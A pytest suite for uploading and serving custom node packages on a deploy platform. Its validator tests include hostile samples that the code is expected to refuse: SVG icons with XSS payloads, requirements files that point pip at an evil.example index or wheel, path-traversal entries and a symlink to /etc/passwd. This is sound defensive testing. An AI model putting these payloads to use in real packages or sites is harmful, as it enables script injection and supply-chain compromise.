# =============================================================================
# MIT License
# Copyright (c) 2026 Aparavi Software AG
# =============================================================================

"""
Nodes on the deploy rail: ``rrext_deploy add`` with ``kind: 'node'``.

The account's real deployments backend and file store run over a temporary
folder; only the connection is a stand-in (the shape test_cmd_deploy builds).
"""

import io
import os
import json
import stat
import zipfile
from types import MethodType, SimpleNamespace
from unittest.mock import AsyncMock, MagicMock

import pytest

from ai.account import account
from ai.account import node_deploy
from ai.account.models import resolve_team_permissions
from ai.account.store import Store
from ai.constants import CONST_NODES_CONTRACT
from ai.modules.task.commands.cmd_deploy import DeployCommands

# HTML parsing turns the instruction into a comment and lets the img out of the svg
PI_BREAKOUT = '<svg xmlns="http://www.w3.org/2000/svg"><?x ><img/src/onerror=alert(document.domain)>?></svg>'


def _conn(teams=None, developer_id='acme'):
    """A DeployCommands connection with an account: org org-1, user u1, team t1 with task.control."""
    conn = DeployCommands.__new__(DeployCommands)
    DeployCommands.__init__(conn, 1, MagicMock(), MagicMock())
    conn._account_info = SimpleNamespace(
        userId='u1',
        displayName='u1',
        email='u1@example.com',
        devTeam='t1',
        organization={
            'id': 'org-1',
            'developerId': developer_id,
            'permissions': [],
            'teams': teams
            if teams is not None
            else [{'id': 't1', 'name': 'research', 'permissions': ['task.control']}],
        },
        sysPermissions=[],
    )
    conn.build_response = lambda request, body=None: {'success': True, 'body': body or {}}
    conn.debug_message = MagicMock()

    # Real team-permission semantics, as test_cmd_deploy's harness (TaskConn.verify_team_permission)
    def verify_team_permission(self, team_id, perm):
        if perm not in resolve_team_permissions(self._account_info, team_id):
            raise PermissionError(f"Permission '{perm}' denied")

    conn.verify_team_permission = MethodType(verify_team_permission, conn)
    server = MagicMock()
    server.broadcast_server_event = AsyncMock()
    conn._server = server
    return conn


def _package(module='acme__echo', services=None, files=None, marker=None, symlink=None):
    """A .rrnode: one folder named after the module, with its marker and a services.json."""
    node_id = module.replace('__', '.', 1)
    definition = {'protocol': f'{node_id}://', 'node': 'python', 'path': f'nodes.{module}', 'icon': 'echo.svg'}
    contents = {
        '.rrnode': json.dumps(marker if marker is not None else {'name': module, 'contract': CONST_NODES_CONTRACT}),
        'services.json': json.dumps({**definition, **(services or {})}),
        'echo.svg': '<svg/>',
        'IGlobal.py': '',
        **(files or {}),
    }
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, 'w') as archive:
        for name, text in contents.items():
            if text is not None:
                archive.writestr(name if name.startswith('../') or '/' in name else f'{module}/{name}', text)
        if symlink:
            link = zipfile.ZipInfo(f'{module}/{symlink}')
            link.external_attr = (stat.S_IFLNK | 0o777) << 16
            archive.writestr(link, '/etc/passwd')
    return buffer.getvalue()


@pytest.fixture
def rail(monkeypatch, tmp_path):
    """The account's real deployments backend and file store over a temp folder, the rail switched on."""
    monkeypatch.setenv('RR_STORE_URL', f'filesystem://{tmp_path}')
    monkeypatch.setenv(node_deploy.RAIL_ENV, '1')
    Store.reset()
    monkeypatch.setattr(account, '_deployments_backend', None)
    monkeypatch.setattr(account, 'review_ladder', True)
    yield
    Store.reset()


async def _add(conn, data, **arguments):
    return await conn._deploy_add({}, {'kind': 'node', 'data': data, **arguments})


async def _versions():
    return await account.deployments_versions('org-1', 'acme.echo')


# =============================================================================
# UPLOAD
# =============================================================================


@pytest.mark.asyncio
async def test_a_package_is_added_as_a_private_node_version_with_its_bytes_stored(rail):
    data = _package()

    reply = await _add(_conn(), data)

    (entry,) = await _versions()
    assert reply['body']['artifact']['version'] == entry['version'] == 1
    assert (entry['kind'], entry['state']) == ('node', 'private')
    assert entry['metadata']['node']['module'] == 'acme__echo'
    assert entry['metadata']['node']['icons'] == {'echo.svg': '<svg/>'}
    path = node_deploy.package_path('org-1', entry)
    assert '/store/' not in path
    assert await Store.file_store(_internal(), client_id='u1').read(path) == data


@pytest.mark.asyncio
async def test_without_a_review_ladder_the_stored_version_is_ready(rail, monkeypatch):
    monkeypatch.setattr(account, 'review_ladder', False)

    await _add(_conn(), _package())

    (entry,) = await _versions()
    assert entry['state'] == 'ready'


@pytest.mark.asyncio
async def test_a_package_that_cannot_be_stored_leaves_a_failed_version(rail, monkeypatch):
    async def broken(*args):
        raise OSError('disk full')

    monkeypatch.setattr(node_deploy, 'write_package', broken)

    with pytest.raises(ValueError, match='disk full'):
        await _add(_conn(), _package())

    (entry,) = await _versions()
    assert entry['state'] == 'failed'


@pytest.mark.asyncio
async def test_deploy_to_points_the_rung_at_the_new_node_version(rail):
    reply = await _add(_conn(), _package(), deployTo='@me')

    assert reply['body']['deployment']['version'] == 1
    (row,) = await account.publish_of_app('org-1', 'node', 'acme.echo')
    assert (row['kind'], row['version']) == ('node', 1)


@pytest.mark.asyncio
async def test_a_session_replaced_while_the_package_is_stored_is_refused_the_deploy_and_the_reply(rail, monkeypatch):
    """R314 on the node door: the package is stored for the deploying session; no one-step deploy and no reply."""
    from ai.modules.task.types import SessionChanged

    conn = _conn()
    conn._session_epoch = 0
    conn.build_response = MagicMock()
    writers = []
    write_package = node_deploy.write_package

    async def written_then_replaced(org_id, user_id, entry, data):
        writers.append((org_id, user_id))
        await write_package(org_id, user_id, entry, data)
        # What TaskConn._end_session and on_auth do to the connection
        conn._session_epoch += 1
        conn._account_info = SimpleNamespace(**{**vars(conn._account_info), 'userId': 'u2'})

    monkeypatch.setattr(node_deploy, 'write_package', written_then_replaced)

    with pytest.raises(SessionChanged, match='so it was not deployed'):
        await _add(conn, _package(), deployTo='@me')

    assert writers == [('org-1', 'u1')]
    (entry,) = await _versions()
    assert entry['state'] == 'private'
    assert not await account.publish_of_app('org-1', 'node', 'acme.echo')
    conn.build_response.assert_not_called()


def _caller(user_id, teams):
    """Another member of org-1, as the rung resolver reads them."""
    return SimpleNamespace(
        userId=user_id,
        organization={'id': 'org-1', 'developerId': 'acme', 'permissions': [], 'teams': teams},
        endpoints=None,
    )


@pytest.mark.asyncio
@pytest.mark.parametrize(
    'target, reached, not_reached',
    [
        ('@me', ('u1', []), ('u2', [{'id': 't1', 'name': 'research', 'permissions': []}])),
        ('=team/t1', ('u2', [{'id': 't1', 'name': 'research', 'permissions': []}]), ('u3', [])),
    ],
    ids=['me', 'team'],
)
async def test_a_published_node_resolves_on_its_rung_and_for_nobody_else(rail, target, reached, not_reached):
    from ai.account.pipe_deploy import resolve_pins

    await _add(_conn(), _package(), deployTo=target)

    pin = (await resolve_pins('node', _caller(*reached), 'acme.echo')).first
    assert (pin.deployment.project_id, pin.version) == ('acme.echo', 1)
    assert (await resolve_pins('node', _caller(*not_reached), 'acme.echo')).first is None
    # A node's row is never read as a pipe's
    assert (await resolve_pins('pipe', _caller(*reached), 'acme.echo')).first is None


@pytest.mark.asyncio
async def test_a_draft_node_is_not_published_to_the_store(rail):
    with pytest.raises(ValueError, match='not approved for the store'):
        await _add(_conn(), _package(), deployTo='@public')

    assert await account.publish_of_app('org-1', 'node', 'acme.echo') == []


@pytest.mark.asyncio
@pytest.mark.parametrize('switch', ['unset', '0'])
async def test_a_server_whose_rail_is_off_takes_no_node(rail, monkeypatch, switch):
    if switch == 'unset':
        monkeypatch.delenv(node_deploy.RAIL_ENV)
    else:
        monkeypatch.setenv(node_deploy.RAIL_ENV, switch)

    with pytest.raises(ValueError, match='Uploading nodes is off'):
        await _add(_conn(), _package())

    assert await _versions() == []


@pytest.mark.asyncio
async def test_a_caller_without_task_control_cannot_upload(rail):
    conn = _conn(teams=[{'id': 't1', 'name': 'research', 'permissions': ['task.monitor']}])

    with pytest.raises(PermissionError):
        await _add(conn, _package())

    assert await _versions() == []


@pytest.mark.asyncio
@pytest.mark.parametrize('data', [None, b'', 'text'])
async def test_an_upload_without_a_binary_package_is_refused(rail, data):
    with pytest.raises(ValueError, match='binary frame'):
        await _add(_conn(), data)


@pytest.mark.asyncio
async def test_an_org_without_a_developer_id_cannot_upload(rail):
    with pytest.raises(node_deploy.NodePackageInvalid, match='registered developer id'):
        await _add(_conn(developer_id=None), _package())


@pytest.mark.asyncio
async def test_a_package_over_the_size_limit_is_refused(rail, monkeypatch):
    monkeypatch.setattr(node_deploy, '_ZIP_MAX_ZIPPED', 10)

    with pytest.raises(node_deploy.NodePackageInvalid, match='over the'):
        await _add(_conn(), _package())


@pytest.mark.asyncio
async def test_a_package_for_another_node_contract_is_refused(rail):
    other = CONST_NODES_CONTRACT + 1
    with pytest.raises(node_deploy.NodePackageInvalid, match=f'node contract {other}'):
        await _add(_conn(), _package(marker={'name': 'acme__echo', 'contract': other}))


@pytest.mark.parametrize(
    'package, refusal',
    [
        (lambda: b'not a zip', 'not a zip'),
        (lambda: _package(services={'node': 'cpp'}), r'a C\+\+ node cannot be uploaded'),
        (lambda: _package(services={'protocol': 'acme.other://'}), 'protocol must be acme.echo://'),
        (lambda: _package(services={'path': 'nodes.elsewhere'}), 'path must be nodes.acme__echo'),
        (lambda: _package(module='other__echo'), 'must be acme.<name>'),
        (lambda: _package(module='webhook'), 'must be acme.<name>'),
        (lambda: _package(files={'../escape.py': ''}), 'unsafe path'),
        (lambda: _package(files={'other/stray.py': ''}), 'one folder, the node'),
        (lambda: _package(symlink='link'), 'symlink'),
        (lambda: _package(marker={}, files={'.rrnode': None}), 'no .rrnode marker'),
        (lambda: _package(files={'services.json': None}), 'no services.json'),
        (lambda: _package(services={'icon': '../../icon.svg'}), 'must be a file inside the node'),
        (lambda: _package(services={'icon': 'missing.svg'}), 'is not in the package'),
        (lambda: _package(files={'echo.svg': '<svg><script>alert(1)</script></svg>'}), 'holds <script>'),
        (lambda: _package(files={'echo.svg': '<svg><image href="#x" onerror="alert(1)"/></svg>'}), 'sets onerror'),
        (
            lambda: _package(files={'echo.svg': '<svg><foreignObject><div/></foreignObject></svg>'}),
            'holds <foreignobject>',
        ),
        (lambda: _package(files={'echo.svg': '<svg><use href="javascript:alert(1)"/></svg>'}), 'sets href'),
        (lambda: _package(files={'echo.svg': PI_BREAKOUT}), 'other than SVG elements'),
        (lambda: _package(files={'echo.svg': '<svg><style>body{display:none}</style></svg>'}), 'holds <style>'),
        (lambda: _package(files={'echo.svg': '<svg><rect fill="url(https://evil.example/x)"/></svg>'}), 'sets fill'),
        (lambda: _package(files={'echo.svg': '<!DOCTYPE svg [<!ENTITY a "a">]><svg/>'}), 'other than SVG elements'),
        (
            lambda: _package(
                files={'echo.svg': '<svg xmlns="http://www.w3.org/2000/svg"><!--><b>x</b>--><path d="M0 0"/></svg>'}
            ),
            'other than SVG elements',
        ),
        (lambda: _package(files={'echo.svg': '<svg><image href="https://evil.example/x.png"/></svg>'}), 'sets href'),
        (lambda: _package(files={'echo.svg': 'not svg'}), 'is not SVG'),
        (
            lambda: _package(files={'requirements.txt': '-i https://evil.example/simple\nrequests'}),
            'not a package name',
        ),
        (lambda: _package(files={'requirements.txt': 'pkg @ https://evil.example/pkg.whl'}), 'not a package name'),
        (lambda: _package(files={'requirements.txt': './vendor/pkg'}), 'not a package name'),
        (lambda: _package(files={'requirements.txt': 'pkg @ file:/tmp/pkg'}), 'not a package name'),
        (lambda: _package(files={'REQUIREMENTS.TXT': '--index-url https://evil.example/simple'}), 'not a package name'),
        (lambda: _package(files={'requirements.txt': 'C:\\wheels\\pkg.whl'}), 'not a package name'),
        (lambda: _package(files={'requirements.txt': 'vendor/pkg.whl'}), 'not a package name'),
        (lambda: _package(files={'requirements.txt': 'demo @ /tmp/demo.whl'}), 'not a package name'),
        (
            lambda: _package(files={'acme__echo/helper/requirements.txt': 'requests'}),
            'requirements go at the top of the node',
        ),
        (
            lambda: _package(files={'acme__echo/helper/overrides.txt': 'requests'}),
            'requirements go at the top of the node',
        ),
        (lambda: _package(files={'overrides.txt': '-r /etc/shared/pins.in'}), 'not a package name'),
        (lambda: _package(files={'overrides.txt': 'pkg @ https://evil.example/pkg.whl'}), 'not a package name'),
        (lambda: _package(files={'acme__echo/services.json.': '{"node": "cpp"}'}), r'ends in "\." or a space'),
        (lambda: _package(files={'echo.svg ': '<svg/>'}), r'ends in "\." or a space'),
        (
            lambda: _package(files={'acme__echo/services.x.json/services.json': '{"node": "cpp"}'}),
            'folder named services',
        ),
        (lambda: _package(files={'services.json': '{"protocol": '}), 'is not valid JSON'),
        (lambda: _package(marker=['not', 'an', 'object']), 'is not a JSON object'),
        (
            lambda: _package(files={'echo.svg': None, 'C:evil.svg': '<svg/>'}, services={'icon': 'C:evil.svg'}),
            "may not contain ':'",
        ),
        (lambda: _package(module='acme__Echo'), 'in lowercase'),
        (lambda: _package(files={'acme__echo/./services.json': '{"node": "cpp"}'}), r'empty, "\." or "\.\." segment'),
        (lambda: _package(files={'acme__echo//IGlobal.py': ''}), r'empty, "\." or "\.\." segment'),
        (lambda: _package(files={'ECHO.SVG': '<svg/>'}), 'two entries with the same path'),
        (
            lambda: _package(files={'echo.svg': '<svg><rect style="position:fixed;inset:0;z-index:9"/></svg>'}),
            'sets style',
        ),
        (lambda: _package(files={'echo.svg': '<svg><rect class="fixed inset-0"/></svg>'}), 'sets class'),
        (lambda: _package(files={'echo.svg': '<svg><rect fill="URL(https://evil.example/x)"/></svg>'}), 'sets fill'),
        (
            lambda: _package(files={'echo.svg': '<svg><rect style="fill:u\\72l(https://evil.example/x)"/></svg>'}),
            'sets style',
        ),
        (lambda: _package(files={'acme__echo/_depends_hooks.py': ''}), 'holds a _depends_hooks.py'),
        (lambda: _package(files={'acme__echo/sub/_DEPENDS_HOOKS.PY': ''}), 'holds a _depends_hooks.py'),
        (lambda: _package(files={'echo_.svg': '<svg/>', 'echo?.svg': '<svg/>'}), 'path with one of'),
        (lambda: _package(files={'IGlobal*.py': ''}), 'path with one of'),
        (lambda: _package(files={'a"b|c<d>.txt': ''}), 'path with one of'),
    ],
    ids=[
        'not-a-zip',
        'cpp',
        'protocol',
        'path',
        'outside-namespace',
        'bare-built-in',
        'traversal',
        'two-folders',
        'symlink',
        'no-marker',
        'no-services',
        'icon-dotdot',
        'icon-missing',
        'icon-script',
        'icon-handler',
        'icon-foreign-object',
        'icon-javascript-url',
        'icon-processing-instruction',
        'icon-style',
        'icon-outside-url',
        'icon-doctype',
        'icon-comment',
        'icon-outside-image',
        'icon-not-xml',
        'requirement-index',
        'requirement-url',
        'requirement-local-path',
        'requirement-file',
        'requirement-uppercase-file',
        'requirement-windows-path',
        'requirement-bare-relative-path',
        'requirement-direct-reference-to-a-path',
        'requirements-below-the-top',
        'overrides-below-the-top',
        'overrides-include',
        'overrides-url',
        'trailing-dot-definition',
        'trailing-space-icon',
        'definitions-folder',
        'services-not-json',
        'marker-not-object',
        'windows-drive-entry',
        'uppercase-module',
        'dot-segment',
        'empty-segment',
        'same-path-other-case',
        'icon-fixed-style',
        'icon-class',
        'icon-uppercase-url',
        'icon-css-escape',
        'depends-hook',
        'depends-hook-nested-uppercase',
        'windows-question-mark',
        'windows-asterisk',
        'windows-reserved',
    ],
)
@pytest.mark.asyncio
async def test_a_hostile_or_malformed_package_is_refused_and_adds_no_version(rail, package, refusal):
    with pytest.raises(node_deploy.NodePackageInvalid, match=refusal):
        await _add(_conn(), package())

    assert await _versions() == []


def test_an_icon_that_is_only_a_drawing_is_kept():
    svg = (
        '<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">'
        '<defs><linearGradient id="g"><stop offset="0"/></linearGradient></defs>'
        '<rect fill="url(#g)" style="opacity:.5; fill:#123; stroke-width:2"/><use xlink:href="#g"/>'
        '<rect fill=\'url("#g")\'/><rect stroke="url( #g)"/>'
        '<image href="data:image/png;base64,iVBORw0KGgo="/></svg>'
    )

    node = node_deploy.inspect_package(_package(files={'echo.svg': svg}), 'acme')

    assert node['icons'] == {'echo.svg': svg}


def test_a_requirement_that_names_a_package_is_kept():
    node = node_deploy.inspect_package(
        _package(
            files={
                'requirements.txt': '# pinned by the server\nrequests  # see https://pypi.org\n'
                'numpy[extra]; python_version>"3"'
            }
        ),
        'acme',
    )

    assert node['nodeId'] == 'acme.echo'


def _internal():
    from ai.account.models import RequestContext

    return RequestContext.internal('test')


# =============================================================================
# RESOLVE AND RUN
# =============================================================================


PIPELINE = {'schema': 2, 'components': [{'id': 'w', 'provider': 'webhook'}, {'id': 'e', 'provider': 'acme.echo'}]}


@pytest.fixture
def engine(rail, monkeypatch, tmp_path):
    """What the engine answers for a published node's definitions, and the nodes/ folder runs unpack into."""
    from ai.modules.task import node_store

    nodes_dir = tmp_path / 'nodes'
    nodes_dir.mkdir()
    listed = {'services': {'acme.echo': {'title': 'Echo', 'properties': {'p': 1}}}}
    monkeypatch.setattr(node_store, 'getServiceDefinitions', lambda custom, internal: listed)
    monkeypatch.setattr(node_store.node_release, 'nodes_dir', lambda: str(nodes_dir))
    monkeypatch.setattr(node_store, '_definitions', {})
    monkeypatch.setattr(node_store, '_schemas', {})
    return node_store


@pytest.mark.asyncio
async def test_a_run_resolves_the_version_its_callers_rung_serves(engine):
    await _add(_conn(), _package(), deployTo='@me')

    nodes = await engine.resolve(_caller('u1', []), PIPELINE)

    assert list(nodes) == ['acme.echo']
    assert (nodes['acme.echo']['version'], nodes['acme.echo']['module']) == (1, 'acme__echo')
    assert nodes['acme.echo']['schema'] == {'properties': {'p': 1}}


@pytest.mark.asyncio
async def test_a_run_naming_a_node_not_published_to_its_caller_is_refused(engine):
    await _add(_conn(), _package(), deployTo='@me')

    with pytest.raises(PermissionError, match='acme.echo is not published to you'):
        await engine.resolve(_caller('u2', []), PIPELINE)


@pytest.mark.asyncio
async def test_a_key_scoped_to_its_pipelines_still_resolves_their_nodes(engine):
    from ai.account.models import AccountInfo

    await _add(_conn(), _package(), deployTo='@me')
    caller = AccountInfo(
        userId='u1',
        organization={'id': 'org-1', 'name': 'Acme', 'developerId': 'acme', 'permissions': [], 'teams': []},
        endpoints=['acme.pipe.*'],
    )

    assert list(await engine.resolve(caller, PIPELINE)) == ['acme.echo']


@pytest.mark.asyncio
async def test_with_the_rail_off_a_run_naming_a_published_node_is_refused(engine, monkeypatch):
    await _add(_conn(), _package(), deployTo='@me')
    monkeypatch.delenv(node_deploy.RAIL_ENV)

    # The copy an earlier run unpacked is still in nodes/, so the name is refused, not left to the engine
    with pytest.raises(PermissionError, match='acme.echo is not served: this server runs without'):
        await engine.resolve(_caller('u1', []), PIPELINE)
    assert (
        await engine.resolve(_caller('u1', []), {'schema': 2, 'components': [{'id': 'w', 'provider': 'webhook'}]}) == {}
    )
    assert await engine.resolve(_caller('u1', [])) == {}


@pytest.mark.asyncio
async def test_a_resolved_node_serves_the_lookups_of_its_request_alone(engine):
    import contextvars

    await _add(_conn(), _package(), deployTo='@me')
    nodes = await engine.resolve(_caller('u1', []), PIPELINE)

    def elsewhere():
        return engine.served('acme.echo'), engine.schema('acme.echo'), engine.custom()

    engine.use(nodes)

    assert engine.served('ACME.Echo')['path'] == 'nodes.acme__echo'
    assert engine.schema('acme.echo') == {'properties': {'p': 1}}
    assert [d['protocol'] for d in engine.custom()] == ['acme.echo://']
    # Another request (a fresh context) sees none of it
    assert contextvars.Context().run(elsewhere) == (None, None, [])


@pytest.mark.asyncio
async def test_a_run_unpacks_the_version_it_resolved_and_only_once(engine, monkeypatch):
    await _add(_conn(), _package(), deployTo='@me')
    nodes = await engine.resolve(_caller('u1', []), PIPELINE)

    await engine.place_published(nodes)

    folder = os.path.join(engine.node_release.nodes_dir(), 'acme__echo')
    assert engine.node_packages.digest_of(folder) == nodes['acme.echo']['sha256']

    async def unread(node):
        pytest.fail('an unpacked version is not read again')

    monkeypatch.setattr(node_deploy, 'read_package', unread)
    await engine.place_published(nodes)


@pytest.mark.asyncio
@pytest.mark.parametrize(
    'target, reached, not_reached',
    [
        ('@me', ('u1', []), ('u2', [{'id': 't1', 'name': 'research', 'permissions': []}])),
        ('=team/t1', ('u2', [{'id': 't1', 'name': 'research', 'permissions': []}]), ('u3', [])),
    ],
    ids=['me', 'team'],
)
async def test_the_catalogue_resolves_every_node_published_to_the_caller(engine, target, reached, not_reached):
    await _add(_conn(), _package(), deployTo=target)

    nodes = await engine.resolve(_caller(*reached))

    assert list(nodes) == ['acme.echo']
    assert nodes['acme.echo']['definition'] == {'title': 'Echo', 'properties': {'p': 1}}
    assert await engine.resolve(_caller(*not_reached)) == {}


def _misc(caller):
    """A MiscCommands connection of ``caller`` (test_cmd_misc's shape)."""
    from ai.modules.task.commands.cmd_misc import MiscCommands

    conn = MiscCommands.__new__(MiscCommands)
    conn._account_info = caller
    conn.build_response = lambda request, body=None: {'body': body}
    conn.debug_message = MagicMock()
    return conn


@pytest.mark.asyncio
async def test_the_catalogue_lists_a_node_to_its_callers_and_never_in_the_shared_cache(engine, monkeypatch):
    from ai.modules.task import services_catalog
    from ai.modules.task.commands.cmd_misc import MiscCommands

    # The engine lists what it is given, so a published definition reaching the build would show
    monkeypatch.setattr(
        services_catalog,
        'getServiceDefinitions',
        lambda custom: {
            # The engine's scan also registers a published copy an earlier run left in nodes/
            'services': {'acme.left': {'title': 'L'}, **{d['protocol'].split(':')[0]: {'title': 'T'} for d in custom}},
            'version': 1,
        },
    )
    services_catalog.invalidate()
    await _add(_conn(), _package(), deployTo='@me')
    owner, other = _misc(_caller('u1', [])), _misc(_caller('u2', []))
    # The first build happens inside a request that serves the node
    engine.use(await engine.resolve(_caller('u1', [])))

    summary = (await MiscCommands.on_rrext_services(owner, {}))['body']
    one = (await MiscCommands.on_rrext_services(owner, {'arguments': {'service': 'acme.echo'}}))['body']
    every = (await MiscCommands.on_rrext_services(owner, {'arguments': {'definitions': True}}))['body']

    assert summary['services']['acme.echo'] == {'title': 'Echo', 'icon': '0'}
    assert summary['icons']['0'] == '<svg/>'
    assert one == every['services']['acme.echo'] == {'title': 'Echo', 'properties': {'p': 1}}
    assert not [name for name in (await MiscCommands.on_rrext_services(other, {}))['body']['services'] if '.' in name]
    assert await services_catalog.get_service('acme.echo') is None
    services_catalog.invalidate()


@pytest.mark.asyncio
async def test_validate_sees_the_node_published_to_its_caller(engine, monkeypatch):
    from ai.modules.task.commands import cmd_misc
    from ai.modules.task.commands.cmd_misc import MiscCommands

    await _add(_conn(), _package(), deployTo='@me')
    seen = []
    monkeypatch.setattr(cmd_misc, 'validatePipeline', lambda payload, custom: seen.append(custom) or {})
    monkeypatch.setattr(account, 'get_merged_env', AsyncMock(return_value={}))
    pipeline = {'schema': 2, 'components': [{'id': 'e', 'provider': 'acme.echo'}], 'source': 'e'}

    await MiscCommands.on_rrext_validate(_misc(_caller('u1', [])), {'arguments': {'pipeline': pipeline}})
    # The node config panel's form: one component
    component = {'version': 1, 'component': {'id': 'e', 'provider': 'acme.echo'}}
    await MiscCommands.on_rrext_validate(_misc(_caller('u1', [])), {'arguments': {'pipeline': component}})

    assert [[d['protocol'] for d in custom] for custom in seen] == [['acme.echo://'], ['acme.echo://']]
    with pytest.raises(PermissionError, match='acme.echo is not published to you'):
        await MiscCommands.on_rrext_validate(_misc(_caller('u2', [])), {'arguments': {'pipeline': pipeline}})


@pytest.mark.asyncio
async def test_the_config_panel_resolves_the_node_published_to_its_caller(engine, monkeypatch):
    from ai.modules.task.commands import cmd_misc
    from ai.modules.task.commands.cmd_misc import MiscCommands

    await _add(_conn(), _package(), deployTo='@me')

    class View(dict):
        params, param_keys, env_keys = {}, (), ()

        def to_dict(self):
            return dict(self)

        def path_of(self, key):
            return key

    def resolve_node_config(provider, config):
        # What the real resolver reads first: the node's schema, as this request serves it
        schema = engine.schema(provider)
        if schema is None:
            raise LookupError(f'unknown service {provider}')
        return View(schema)

    monkeypatch.setattr(cmd_misc, 'resolve_node_config', resolve_node_config)
    request = {'arguments': {'provider': 'acme.echo', 'config': {}}}

    with pytest.raises(PermissionError, match='acme.echo is not published to you'):
        await MiscCommands.on_rrext_resolve_config(_misc(_caller('u2', [])), request)
    view = await MiscCommands.on_rrext_resolve_config(_misc(_caller('u1', [])), request)
    assert view['body']['resolved'] == {'properties': {'p': 1}}


@pytest.mark.asyncio
async def test_an_engine_never_replaces_the_files_of_a_version_another_engine_runs(engine, monkeypatch):
    from ai.modules.task.task_engine import TaskEngine
    from ai.modules.task.types import EngineState

    await _add(_conn(), _package(), deployTo='@me')
    first = await engine.resolve(_caller('u1', []), PIPELINE)
    await _add(_conn(), _package(services={'title': 'v2'}), deployTo='@me')
    second = await engine.resolve(_caller('u1', []), PIPELINE)
    monkeypatch.setattr(engine, 'place', lambda resolved, isolated=False: [])

    def task(nodes, state, pool):
        built = TaskEngine.__new__(TaskEngine)
        built.nodes, built.state, built._server = nodes, state, SimpleNamespace(engines=pool)
        built._launcher = SimpleNamespace(isolated=True)
        return built

    pool = {}
    running = pool['a'] = task(first, EngineState.RUNNING, pool)
    # The published node's folder is among those an isolated run copies into its container
    assert await running._place_nodes({}) == ['acme__echo']
    starting = pool['b'] = task(second, EngineState.NEW, pool)

    # Both read the one nodes/: the version the running engine loads stays on disk
    with pytest.raises(RuntimeError, match=r'acme.echo v1 is running on this server; v2 runs once it stops'):
        await starting._place_nodes({})
    folder = os.path.join(engine.node_release.nodes_dir(), 'acme__echo')
    assert engine.node_packages.digest_of(folder) == first['acme.echo']['sha256']

    # Once it stopped, the next version replaces it
    running.state = EngineState.STOPPED
    await starting._place_nodes({})
    assert engine.node_packages.digest_of(folder) == second['acme.echo']['sha256']

    # Its own version on disk is no pass while another engine starts the other one: that start replaces the files
    pool['c'] = task(first, EngineState.STARTING, pool)
    with pytest.raises(RuntimeError, match=r'acme.echo v1 is running on this server; v2 runs once it stops'):
        await task(second, EngineState.NEW, pool)._place_nodes({})


@pytest.mark.asyncio
async def test_a_published_node_runs_only_in_a_container(engine, monkeypatch):
    from ai.modules.task.task_engine import TaskEngine
    from ai.modules.task.types import EngineState

    await _add(_conn(), _package(), deployTo='@me')
    resolved = await engine.resolve(_caller('u1', []), PIPELINE)
    monkeypatch.setattr(engine, 'place', lambda resolved, isolated=False: [])

    def task(nodes, isolated):
        built = TaskEngine.__new__(TaskEngine)
        built.nodes, built.state, built._server = nodes, EngineState.NEW, SimpleNamespace(engines={})
        built._launcher = SimpleNamespace(isolated=isolated)
        return built

    # On the server's host (spawn) the run is refused before anything is unpacked
    with pytest.raises(PermissionError, match=r'acme.echo is published and runs only in a container'):
        await task(resolved, isolated=False)._place_nodes({})
    assert not os.path.exists(os.path.join(engine.node_release.nodes_dir(), 'acme__echo'))

    # A run with no published node is not touched
    assert await task({}, isolated=False)._place_nodes({}) == []
    # In a container it is placed
    assert await task(resolved, isolated=True)._place_nodes({}) == ['acme__echo']


@pytest.mark.asyncio
async def test_the_catalogue_leaves_out_a_node_no_rung_serves_the_caller(engine, monkeypatch):
    await _add(_conn(), _package(), deployTo='@me')
    listed = account.publish_list

    async def publish_list(org_id, kind, audiences):
        # The store also holds a row no rung serves the caller (withdrawn, in review)
        return [*await listed(org_id, kind, audiences), {'projectId': 'acme.ghost'}]

    monkeypatch.setattr(account, 'publish_list', publish_list)

    assert list(await engine.resolve(_caller('u1', []))) == ['acme.echo']
    with pytest.raises(PermissionError, match='acme.ghost is not published to you'):
        await engine.resolve(_caller('u1', []), {'schema': 2, 'components': [{'id': 'g', 'provider': 'acme.ghost'}]})


@pytest.mark.asyncio
async def test_a_node_the_engine_refuses_is_left_out_of_the_catalogue_and_refuses_a_run(engine, monkeypatch):
    from ai.modules.task import node_store

    await _add(_conn(), _package(), deployTo='@me')
    await _add(_conn(), _package('acme__bad'), deployTo='@me')
    parse = node_store.getServiceDefinitions

    def refusing(definitions, *args):
        if any(d.get('protocol') == 'acme.bad://' for d in definitions):
            raise ValueError('acme.bad: invalid definition')
        return parse(definitions, *args)

    monkeypatch.setattr(node_store, 'getServiceDefinitions', refusing)
    warned = []
    monkeypatch.setattr(node_store, 'warning', warned.append)

    # The catalogue still lists the other node
    assert list(await engine.resolve(_caller('u1', []))) == ['acme.echo']
    assert warned == ['NODE_REFUSED: acme.bad is not served: acme.bad: invalid definition']
    # A run that names it is refused
    with pytest.raises(ValueError, match='invalid definition'):
        await engine.resolve(_caller('u1', []), {'schema': 2, 'components': [{'id': 'b', 'provider': 'acme.bad'}]})


@pytest.mark.asyncio
async def test_an_approved_node_on_the_store_serves_callers_of_every_org(engine, monkeypatch):
    from ai.account.app_deploy import handle_deploy_app
    from ai.modules.task.commands.cmd_pipe import DeployPipeCommands

    conn = _conn()
    conn.build_error = lambda request, message: {'success': False, 'message': message}
    await _add(conn, _package())
    pointer = DeployPipeCommands.__new__(DeployPipeCommands)
    pointer.__dict__.update(conn.__dict__)
    store = {'projectId': 'acme.echo', 'version': 1, 'teamId': '@public'}

    # The developer submits it for review; a version in review never goes public
    reply = await handle_deploy_app(conn, {'arguments': {'subcommand': 'submit', 'appId': 'acme.echo', 'version': 1}})
    assert reply.get('success', True), reply
    with pytest.raises(ValueError, match="state 'submit'"):
        await pointer._deploy_deploy({}, store)

    # The reviewer approves it, and the store serves it
    await account.set_artifact_state('org-1', 'acme.echo', 1, 'ready', {'userId': 'admin'})
    await pointer._deploy_deploy({}, store)
    member = _caller('u3', [])
    assert list(await engine.resolve(member)) == ['acme.echo']
    monkeypatch.setattr(account, 'get_org_of_developer_id', AsyncMock(return_value='org-1'))
    stranger = SimpleNamespace(
        userId='x1', organization={'id': 'org-2', 'developerId': 'zeta', 'teams': []}, endpoints=None
    )
    nodes = await engine.resolve(stranger, PIPELINE)
    assert (nodes['acme.echo']['version'], nodes['acme.echo']['orgId']) == (1, 'org-1')

    # The catalogue lists it too: a SaaS store lists the public rung of every org under ''
    listed = account.publish_list

    async def publish_list(org_id, kind, audiences):
        return await listed('org-1' if org_id == '' else org_id, kind, audiences)

    monkeypatch.setattr(account, 'publish_list', publish_list)
    monkeypatch.setattr(account, 'capabilities', ('saas',), raising=False)
